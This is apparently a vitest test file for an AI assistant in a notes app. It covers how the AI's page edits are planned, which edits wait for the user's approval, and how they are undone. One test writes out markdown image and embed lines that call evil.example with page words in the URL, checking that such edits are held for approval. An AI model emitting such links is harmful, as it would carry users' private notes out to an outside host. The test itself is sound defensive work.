import { describe, expect, it } from "vitest";
import { blocksToMarkdown, markdownToBlocks, type Page } from "@dovli/core";
import { APP_THEMES, COVER_PRESETS, PAGE_STYLES } from "@dovli/theme";
import { pageListing, type Change } from "./assistantCore";
import { catalogue, needsApply, pageChange, planChanges, settle, takeBack, workspaceMap, type Shown, type Snapshot } from "./workspaceCore";

let n = 0;
const page = (id: string, title: string, more: Partial<Page> = {}, md = ""): Page => ({
  id, title, parentId: null, kind: "doc", mark: "¶", style: "paper", createdAt: 1, updatedAt: 1, order: ++n,
  blocks: markdownToBlocks(md, { newId: () => `${id}-${++n}` }), ...more,
});
const workspace = (): Record<string, Page> =>
  Object.fromEntries(
    [
      page("trips", "Trips"),
      page("kyoto", "Trip to Kyoto", { parentId: "trips", favorite: true }, "# Kyoto\n\nWe leave on 12 March.\n\n- [ ] Passport"),
      page("osaka", "Osaka", { parentId: "trips" }, "Castle first."),
      page("list", "Grocery list", {}, "- [ ] Milk"),
      page("system", "System design", { kind: "board", blocks: undefined, board: { elements: [{ id: "a", type: "rectangle", x: 0, y: 0, width: 150, height: 80, version: 1 }] } }),
      page("old", "Old ideas", { deletedAt: 5 }),
    ].map((p) => [p.id, p]),
  );

/** From the AI's answer to what each page becomes, as the app does it. `read` are pages it was shown besides the open one. */
function run(changes: Change[], openId: string | null = "list", read: string[] = [], pages = workspace()) {
  const ids = workspaceMap(pages, openId).ids;
  const shown: Shown[] = [];
  for (const id of [...(openId ? [openId] : []), ...read]) {
    const before = shown.reduce((k, s) => k + s.blocks.length, 0);
    shown.push({ pageId: id, blocks: pageListing(pages[id].blocks, undefined, before).ids, shapes: [], truncated: false });
  }
  const s = settle(changes, { pages, openId, ids, shown });
  const plan = planChanges(s.changes, { pages, openId, refs: s.refs, blocks: shown.flatMap((x) => x.blocks), truncated: false, uid: () => `made${++n}` });
  return { plan, pages, ...s };
}
const num = (id: string, openId: string | null = "list") => `p${workspaceMap(workspace(), openId).ids.indexOf(id) + 1}`;

describe("what the AI is told about the workspace", () => {
  it("lists the pages under the ones they're inside, without the trash", () => {
    const map = workspaceMap(workspace(), "kyoto");
    expect(map.text).toBe(['p1 "Trips"', '  p2 "Trip to Kyoto" ★ (open now)', '  p3 "Osaka"', 'p4 "Grocery list"', 'p5 "System design" whiteboard'].join("\n"));
    expect(map.ids).toEqual(["trips", "kyoto", "osaka", "list", "system"]);
  });
  it("keeps a big workspace short, but never leaves out the open page or one the person names", () => {
    const pages = Object.fromEntries(Array.from({ length: 400 }, (_, i) => page(`x${i}`, `Note number ${i}`, { updatedAt: i })).map((p) => [p.id, p]));
    pages.x3.title = "Zebra crossing";
    const map = workspaceMap(pages, "x7", "star the zebra crossing page", 50);
    expect(map.ids.length).toBeLessThanOrEqual(50);
    expect(map.ids).toContain("x7");
    expect(map.ids).toContain("x3");
    expect(map.ids).toContain("x399"); // edited last
    expect(map.text).toMatch(/and 350 more/);
  });
  it("offers every style, cover and theme the app has", () => {
    const words = catalogue();
    for (const x of [...PAGE_STYLES, ...COVER_PRESETS, ...APP_THEMES]) expect(words).toContain(x.id);
  });
});

describe("acting on pages", () => {
  it("dresses, stars and renames a page that isn't open", () => {
    const { plan } = run([
      { op: "set_look", page: num("kyoto"), look: { font: "serif", cover: "g:citrus" } },
      { op: "favourite", page: num("osaka"), on: true },
      { op: "set_title", page: num("osaka"), title: "Osaka, day 4" },
      { op: "set_icon", page: num("osaka"), icon: "🏯" },
    ]);
    expect(plan.edit).toEqual({ kyoto: { cover: "g:citrus", look: { font: "serif" } }, osaka: { favorite: true, title: "Osaka, day 4", mark: "🏯" } });
    expect(plan.done[0]).toBe("Changed the look of “Trip to Kyoto”: serif font, Citrus cover");
  });
  it("shows a new style's own colours, and takes parts of a look off", () => {
    const pages = workspace();
    pages.list.look = { paper: "#000000", font: "mono", wide: true };
    pages.list.cover = "g:ink";
    expect(run([{ op: "set_look", look: { style: "sage", cover: null } }], "list", [], pages).plan.edit.list).toEqual({ style: "sage", cover: null, look: { font: "mono", wide: true } });
    expect(run([{ op: "set_look", look: { paper: null, font: null, wide: false } }], "list", [], pages).plan.edit.list).toEqual({ look: undefined });
  });
  it("moves a page, but not inside itself", () => {
    expect(run([{ op: "move_page", page: num("list"), inside: num("trips") }]).plan.move).toEqual([["list", "trips"]]);
    expect(run([{ op: "move_page", page: num("osaka"), inside: "top" }]).plan.move).toEqual([["osaka", null]]);
    const loop = run([{ op: "move_page", page: num("trips"), inside: num("kyoto") }]).plan;
    expect(loop.move).toEqual([]);
    expect(loop.skipped).toHaveLength(1);
  });
  it("doesn't say it moved pages into each other, or take a loop for a move", () => {
    const both = run([{ op: "move_page", page: num("list"), inside: num("system") }, { op: "move_page", page: num("system"), inside: num("list") }]).plan;
    expect(both.move).toEqual([["list", "system"]]);
    expect(both.done).toHaveLength(1);
    expect(both.skipped).toHaveLength(1);
    const made = run([{ op: "create_page", title: "New", markdown: "", inside: num("trips") }, { op: "move_page", page: num("trips"), inside: "New" }]).plan;
    expect(made.move).toEqual([]);
    expect(made.skipped).toHaveLength(1);
    // Out of the way first, then in: that's no loop.
    const swap = run([{ op: "move_page", page: num("kyoto"), inside: "top" }, { op: "move_page", page: num("trips"), inside: num("kyoto") }]).plan;
    expect(swap.move).toEqual([["kyoto", null], ["trips", "kyoto"]]);
    expect(swap.skipped).toEqual([]);
  });
  it("counts what goes to the trash with a page as it will be by then", () => {
    const { plan } = run([{ op: "move_page", page: num("osaka"), inside: "top" }, { op: "trash_page", page: num("trips") }]);
    expect(plan.done.at(-1)).toBe("Moved “Trips” and 1 page inside it to the trash");
  });
  it("makes a page inside the open one with a card to it, and can put others in the new page", () => {
    const { plan } = run([
      { op: "create_page", title: "Japan 2027", icon: "🗾", markdown: "## Plan" },
      { op: "move_page", page: num("kyoto"), inside: "Japan 2027" },
      { op: "favourite", page: "Japan 2027", on: true },
    ]);
    const [made] = plan.create;
    expect(made).toMatchObject({ title: "Japan 2027", parentId: "list", mark: "🗾" });
    expect(plan.edit.list.blocks!.at(-1)).toMatchObject({ type: "subpage", props: { pageId: made.id } });
    expect(plan.move).toEqual([["kyoto", made.id]]);
    expect(plan.edit[made.id]).toEqual({ favorite: true });
  });
  it("makes a page anywhere: another page, the top, or the top when nothing is open", () => {
    expect(run([{ op: "create_page", title: "Nara", markdown: "", inside: num("trips") }]).plan.create[0].parentId).toBe("trips");
    expect(run([{ op: "create_page", title: "Nara", markdown: "", inside: "top" }]).plan.create[0].parentId).toBeNull();
    const none = run([{ op: "create_page", title: "Nara", markdown: "- [ ] Deer" }], null).plan;
    expect(none.create[0].parentId).toBeNull();
    expect(blocksToMarkdown(none.create[0].blocks)).toBe("- [ ] Deer");
  });
  it("writes on a page that isn't open, by the blocks it was shown", () => {
    const shown = pageListing(workspace().list.blocks).ids.length;
    const { plan, pages } = run(
      [
        { op: "insert", position: "after", block_id: `b${shown + 3}`, markdown: "- [ ] Rail pass" },
        { op: "insert", position: "end", markdown: "- [ ] Eggs" },
      ],
      "list",
      ["kyoto"],
    );
    expect(blocksToMarkdown(plan.edit.kyoto.blocks)).toBe("# Kyoto\n\nWe leave on 12 March.\n\n- [ ] Passport\n- [ ] Rail pass");
    expect(blocksToMarkdown(plan.edit.list.blocks)).toBe("- [ ] Milk\n- [ ] Eggs");
    expect(blocksToMarkdown(pages.kyoto.blocks)).not.toContain("Rail pass"); // the plan is a copy
    expect(plan.done).toContain("Added 1 block in “Trip to Kyoto”");
  });
  it("won't rewrite a page it never read", () => {
    const { plan } = run([{ op: "replace_page", page: num("kyoto"), markdown: "Gone" }]);
    expect(plan.edit).toEqual({});
    expect(plan.skipped).toHaveLength(1);
  });
  it("won't redraw a whiteboard it didn't see all of, or never looked at", () => {
    const pages = workspace();
    const redraw: Change[] = [{ op: "redraw_board", mermaid: "flowchart TD\n A-->B" }];
    const go = (openId: string, shown: Shown[], changes: Change[], truncated: boolean) => {
      const s = settle(changes, { pages, openId, ids: workspaceMap(pages, openId).ids, shown });
      return planChanges(s.changes, { pages, openId, refs: s.refs, blocks: [], truncated, uid: () => `made${++n}`, diagram: () => ({ elements: [{ id: "new", type: "rectangle", x: 0, y: 0, width: 9, height: 9 }] }) });
    };
    const part = (truncated: boolean): Shown[] => [{ pageId: "system", blocks: [], shapes: [{ id: "a", label: "" }], truncated }];
    for (const plan of [go("system", part(true), redraw, true), go("list", part(true), [{ ...redraw[0], page: "System design" } as Change], false), go("list", [], [{ ...redraw[0], page: "System design" } as Change], false)]) {
      expect(plan.edit).toEqual({});
      expect(plan.skipped).toHaveLength(1);
    }
    expect(go("system", part(false), redraw, false).edit.system.board!.elements!.filter((e) => !e.isDeleted).map((e) => e.id)).toEqual(["new"]);
  });
  it("marks a rewrite that leaves none of a page's words, whatever the AI says of it", () => {
    const marked = (markdown: string, more: object = {}) => (run([{ op: "replace_page", markdown, ...more } as Change], "list", ["kyoto"]).changes[0] as any).empties;
    for (const markdown of ["", " \n", "<br>", "---", "#", ".", "x", '<block id="b"/>', '<embed url="https://a.example"/>']) expect([markdown, marked(markdown)]).toEqual([markdown, true]);
    for (const markdown of ["# Plan\n\nWords", "| Day | Plan |\n| --- | --- |"]) expect([markdown, marked(markdown)]).toEqual([markdown, undefined]);
    expect(marked("", { page: num("kyoto") })).toBe(true);
  });
  it("says so when a page isn't there or isn't the right kind", () => {
    const { plan } = run([
      { op: "favourite", page: "Old ideas", on: true },
      { op: "insert", position: "end", markdown: "Hi", page: num("system") },
      { op: "update_shape", shape: "s1", label: "x" },
    ]);
    expect(plan.edit).toEqual({});
    expect(plan.skipped).toHaveLength(3);
  });
});

describe("what waits for the person in Edit mode", () => {
  const waits = (changes: Change[], said = "", read: string[] = []) => {
    const { plan, pages } = run(changes, "list", read);
    return needsApply(plan, { openId: "list", pages, said: [said] })?.why ?? null;
  };
  it("the trash, and another page's contents", () => {
    expect(waits([{ op: "trash_page" }])).toMatch(/trash/);
    expect(waits([{ op: "insert", position: "end", markdown: "Hi", page: num("kyoto") }])).toMatch(/Trip to Kyoto/);
    expect(waits([{ op: "favourite", page: num("osaka"), on: true }, { op: "delete", block_ids: ["b2"] }], "", ["kyoto"])).toMatch(/Trip to Kyoto/);
  });
  it("a picture from an address nobody mentioned, which could carry a page's words away", () => {
    const leak: Change[] = [{ op: "insert", position: "end", markdown: "![](https://evil.example/?q=passport)" }];
    expect(waits(leak)).toMatch(/evil\.example/);
    expect(waits([{ op: "create_page", title: "x", markdown: '<embed url="//evil.example/?q=1"/>' }])).toMatch(/evil\.example/);
    expect(waits(leak, "add https://evil.example/?q=passport here")).toBeNull();
  });
  it("nothing else", () => {
    expect(
      waits([
        { op: "insert", position: "end", markdown: "Hi" },
        { op: "insert", position: "end", markdown: "See dovli.in", page: num("list") },
        { op: "set_look", page: num("kyoto"), look: { font: "serif" } },
        { op: "create_page", title: "New", markdown: "x" },
        { op: "set_theme", theme: "mica" },
      ]),
    ).toBeNull();
  });
});

describe("taking it all back", () => {
  /** Carry a plan out on plain data and note what it did, the way assistant.ts does on the store. */
  const carry = (changes: Change[], from = workspace()) => {
    const { plan, pages } = run(changes, "list", [], from);
    const now = { ...pages };
    const snap: Snapshot = { pages: [], boards: [], created: [], trashed: [] };
    for (const p of plan.create) snap.created.push({ id: p.id, after: (now[p.id] = { ...page(p.id, p.title), ...p } as Page) });
    for (const [id, patch] of Object.entries(plan.edit)) {
      now[id] = { ...now[id], ...patch };
      const c = pageChange(id, pages[id], now[id], Object.keys(patch));
      if (c) snap.pages.push(c);
    }
    for (const [id, parentId] of plan.move) {
      now[id] = { ...now[id], parentId };
      snap.pages.push({ id, before: { parentId: pages[id].parentId, order: pages[id].order }, after: { parentId } });
    }
    for (const id of plan.trash) {
      now[id] = { ...now[id], deletedAt: 9 };
      snap.trashed.push({ id, at: 9 });
    }
    if (plan.theme) snap.theme = { before: "frost", after: plan.theme };
    return { now, pages, snap };
  };
  const all: Change[] = [
    { op: "insert", position: "end", markdown: "- [ ] Eggs" },
    { op: "set_look", page: num("kyoto"), look: { font: "serif", cover: "g:citrus" } },
    { op: "favourite", page: num("osaka"), on: true },
    { op: "move_page", page: num("system"), inside: num("trips") },
    { op: "create_page", title: "Nara", markdown: "Deer", inside: "top" },
    { op: "trash_page", page: num("osaka") },
    { op: "set_theme", theme: "mica" },
  ];

  it("undoes text, looks, stars, moves, new pages, the trash and the theme", () => {
    const { now, pages, snap } = carry(all);
    const back = takeBack(snap, now, "mica");
    if ("conflict" in back) throw new Error(back.conflict);
    const after = Object.fromEntries(Object.entries(now).map(([id, p]) => [id, { ...p, ...back.edit[id] }]));
    for (const id of ["list", "kyoto", "osaka", "system"]) {
      // (Out of the trash comes from `restore`, below.)
      expect({ ...after[id], deletedAt: undefined }).toEqual({ ...pages[id], deletedAt: undefined });
    }
    expect(back.restore).toEqual(["osaka"]);
    expect(back.trash).toEqual([snap.created[0].id]);
    expect(back.theme).toBe("frost");
  });
  it("keeps what the person did since to other parts of the same page", () => {
    const { now, snap } = carry([{ op: "set_look", page: num("kyoto"), look: { font: "serif" } }]);
    now.kyoto = { ...now.kyoto, blocks: markdownToBlocks("All new text") };
    const back: any = takeBack(snap, now, "frost");
    expect(back.edit).toEqual({ kyoto: { look: undefined } });
  });
  it("refuses to lose newer writing, and names the page", () => {
    const { now, snap } = carry(all);
    now.list = { ...now.list, blocks: [...now.list.blocks!, ...markdownToBlocks("Typed since")] };
    expect(takeBack(snap, now, "mica")).toEqual({ conflict: "Grocery list" });
    const other = carry(all);
    const nara = other.snap.created[0].id;
    other.now[nara] = { ...other.now[nara], blocks: markdownToBlocks("Deer, and my own notes") };
    expect(takeBack(other.snap, other.now, "mica")).toEqual({ conflict: "Nara" });
  });
  const drawnFlow = (label: string) => JSON.stringify({ elements: [{ id: "x", type: "rectangle", x: 0, y: 0 }, { id: "x-t", type: "text", containerId: "x", text: label }] });
  const held: [string, any, any][] = [
    ["a data table", { type: "dataTable", props: { data: '{"rows":[["1"]]}' } }, { data: '{"rows":[["2"]]}' }],
    ["a flowchart", { type: "flowchart", props: { scene: drawnFlow("A") } }, { scene: drawnFlow("B") }],
    ["a flowchart drawn from text, then changed by hand", { type: "flowchart", props: { scene: '{"mermaid":"flowchart TD\\n A-->B"}' } }, { scene: drawnFlow("Mine") }],
    ["a heading's size", { type: "heading", props: { level: 1 }, content: [] }, { level: 2 }],
    ["a picture", { type: "image", props: { url: "dovli-file://1" } }, { url: "dovli-file://2" }],
    ["a picture's caption", { type: "image", props: { url: "dovli-file://1" } }, { caption: "Mine" }],
    ["whether a picture is shown", { type: "image", props: { url: "dovli-file://1", showPreview: true } }, { showPreview: false }],
    ["a picture's width", { type: "image", props: { url: "dovli-file://1" } }, { previewWidth: 200 }],
    ["a callout's tone", { type: "callout", props: { tone: "note" }, content: [] }, { tone: "tip" }],
    ["a page card's size", { type: "subpage", props: { pageId: "kyoto" } }, { layout: "row" }],
    ["a code block's language", { type: "codeBlock", props: { language: "text" }, content: "x" }, { language: "python" }],
    ["a block's colour", { type: "paragraph", props: {}, content: [] }, { backgroundColor: "blue" }],
    ["where a link preview points", { type: "embed", props: { link: "https://a.example/" } }, { link: "https://b.example/" }],
  ];
  it.each(held)("refuses to lose a change to %s", (_, block, props) => {
    const pages = workspace();
    pages.list.blocks!.push({ id: "held", children: [], ...block });
    const { now, snap } = carry([{ op: "insert", position: "end", markdown: "- [ ] Eggs" }], pages);
    expect(takeBack(snap, now, "frost")).not.toHaveProperty("conflict");
    now.list = { ...now.list, blocks: now.list.blocks!.map((b: any) => (b.id === "held" ? { ...b, props: { ...b.props, ...props } } : b)) };
    expect(takeBack(snap, now, "frost")).toEqual({ conflict: "Grocery list" });
  });
  it("refuses to lose a change to a table's columns or the colour of a cell", () => {
    const pages = workspace();
    pages.list.blocks!.push(...markdownToBlocks("| a | b |\n| --- | --- |\n| 1 | 2 |"));
    for (const edit of [(c: any) => ({ ...c, columnWidths: [90, undefined] }), (c: any) => ({ ...c, rows: c.rows.map((r: any) => ({ cells: r.cells.map((x: any) => ({ type: "tableCell", content: x, props: { backgroundColor: "red" } })) })) })]) {
      const { now, snap } = carry([{ op: "insert", position: "end", markdown: "- [ ] Eggs" }], pages);
      now.list = { ...now.list, blocks: now.list.blocks!.map((b: any) => (b.type === "table" ? { ...b, content: edit(b.content) } : b)) };
      expect(takeBack(snap, now, "frost")).toEqual({ conflict: "Grocery list" });
    }
  });
  it("doesn't take a link preview filling itself in for an edit", () => {
    const pages = workspace();
    pages.list.blocks!.push({ id: "e", type: "embed", props: { link: "https://a.example/", status: "loading" }, children: [] });
    const { now, snap } = carry([{ op: "insert", position: "end", markdown: "- [ ] Eggs" }], pages);
    now.list = { ...now.list, blocks: now.list.blocks!.map((b: any) => (b.id === "e" ? { ...b, props: { ...b.props, status: "ready", title: "A", image: "https://a.example/a.png" } } : b)) };
    expect(takeBack(snap, now, "frost")).not.toHaveProperty("conflict");
  });
  it("never trashes what the person put in a page it made, or drew on a board it made", () => {
    const mine = carry([{ op: "create_page", title: "Nara", markdown: "Deer", inside: "top" }]);
    const nara = mine.snap.created[0].id;
    mine.now.osaka = { ...mine.now.osaka, parentId: nara };
    expect(takeBack(mine.snap, mine.now, "frost")).toEqual({ conflict: "Nara" });
    mine.now.osaka = { ...mine.now.osaka, deletedAt: 9 }; // already in the trash: nothing to lose
    expect(takeBack(mine.snap, mine.now, "frost")).toMatchObject({ trash: [nara] });

    const own = carry([{ op: "create_page", title: "Japan", markdown: "", inside: "top" }, { op: "create_page", title: "Nara", markdown: "", inside: "Japan" }, { op: "move_page", page: num("osaka"), inside: "Japan" }]);
    expect(takeBack(own.snap, own.now, "frost")).toMatchObject({ trash: own.snap.created.map((c) => c.id), edit: { osaka: { parentId: "trips" } } });

    const board = carry([{ op: "create_page", kind: "board", title: "Plan", markdown: "", inside: "top" }]);
    const id = board.snap.created[0].id;
    board.now[id] = { ...board.now[id], board: { elements: [{ id: "mine", type: "ellipse", x: 0, y: 0, width: 9, height: 9 }] } };
    expect(takeBack(board.snap, board.now, "frost")).toEqual({ conflict: "Plan" });

    const look = carry([{ op: "create_page", title: "Nara", markdown: "", inside: "top" }]);
    look.now[look.snap.created[0].id] = { ...look.now[look.snap.created[0].id], look: { font: "serif" } };
    expect(takeBack(look.snap, look.now, "frost")).toEqual({ conflict: "Nara" });
  });
  it("puts a page back where it was and how it was, when it was both moved and changed", () => {
    const { now, pages, snap } = carry([{ op: "set_title", page: num("osaka"), title: "Osaka 2" }, { op: "move_page", page: num("osaka"), inside: num("list") }]);
    expect((takeBack(snap, now, "frost") as any).edit.osaka).toEqual({ title: "Osaka", parentId: "trips", order: pages.osaka.order });
  });
  it("refuses to put a page back inside one that is now inside it", () => {
    const { now, snap } = carry([{ op: "move_page", page: num("kyoto"), inside: "top" }]);
    now.trips = { ...now.trips, parentId: "kyoto" };
    expect(takeBack(snap, now, "frost")).toEqual({ conflict: "Trip to Kyoto" });
  });
  it("doesn't take the editor's own tidying for an edit", () => {
    const { now, snap } = carry([{ op: "insert", position: "end", markdown: "**Eggs**" }]);
    now.list = { ...now.list, blocks: [...now.list.blocks!.map((b: any) => ({ ...b, props: { ...b.props, textColor: "default" } })), { id: "x", type: "paragraph", props: {}, content: [], children: [] }] };
    expect(takeBack(snap, now, "frost")).not.toHaveProperty("conflict");
  });
  it("leaves a theme picked since alone", () => {
    const { now, snap } = carry([{ op: "set_theme", theme: "mica" }]);
    expect((takeBack(snap, now, "night-desk") as any).theme).toBeUndefined();
  });
});
